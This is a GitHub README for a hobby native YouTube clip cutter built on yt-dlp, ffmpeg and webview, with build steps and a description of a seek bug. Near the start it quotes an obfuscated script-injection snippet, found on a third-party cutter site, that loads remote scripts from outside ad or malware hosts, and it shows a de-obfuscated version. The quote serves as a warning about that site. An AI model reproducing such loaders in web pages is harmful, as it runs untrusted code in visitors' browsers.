# Jerry's simple youtube cutter

I saw a website that promised to cut youtube videos: https://ytcutter.link/ Fun fact: In process of developing this tool, I discovered that ytcutter injects malitious scripts in your browser - not cool. Specifically:
```
<script>
		document.write('<scr' + 'ipt>(function(d,z,s){s.src="https://"+d+"/400/"+z;try{(document.body||document.documentElement).appendChild(s)}catch(e){}})("outsliggooa.com",6081516,document.createElement("script"))</scr' + 'ipt>');
		document.write('<scr' + 'ipt>(function(s,u,z,p){s.src=u,s.setAttribute("data-zone",z),p.appendChild(s);})(document.createElement("script"),"https://inklinkor.com/tag.min.js",6081568,document.body||document.documentElement)</scr' + 'ipt>');
		</script>
```
If you're not sure what are you looking at, here's equivalent code:
```
<script src="https://outsliggooa.com/400/6081516"></script>
<script src="https://inklinkor.com/tag.min.js" data-zone="6081568"></script>
```
So, unexpectedly, writing my own, (with blackjack and hookers) will be a safer experience. But I digress.


This app likely relies on these to be installed (not including webview, this is for video playback):
* gstreamer
* gst-plugins-base
* gst-plugins-good
* gst-libav
* gst-plugins-bad
* gst-plugins-ugly

For webview, I installed gtk4 and webkitgtk-6.0. Not having these on your system will cause failure to build the app. Note that other options are available(see https://github.com/webview/webview):
* gtk4
* webkitgtk-6.0

Finally, internally I include webview project in libs/webview/ - clone the repo there if you want to build my app:
* https://github.com/webview/webview

Anyway, I thought this could be a handy native app, because all ytcutter does is that it presents you with yt-dlp and ffmpeg commands, that are premade with args, but you have to run them yourself, since it is a browser app. Lame. So this is the goal. Having similar interface to ytcutter, but automatically running the commands when users presses the button to download, so it's more streamlined process.

Finally, I'm only pushing this to the GitHub, because I ran into a bug. When I open frontend/index.html in the browser direcly, it works like charm, just like ytcutter. But with natively with webview, the seek is buggy. Generally speaking you can seek forward, but when you seek backwards, the frame freezes, so you can't see where you're at (while the audio seems to seek correctly) and it only fixes itself once you seek forward enough, where the frame originally froze.

Yeah, I almost forgot. I'm running Arch on Wayland (neither of which should affect you) and you can conveniently build the app (once you put webview in libs/ and install dependencies) with ./build.sh
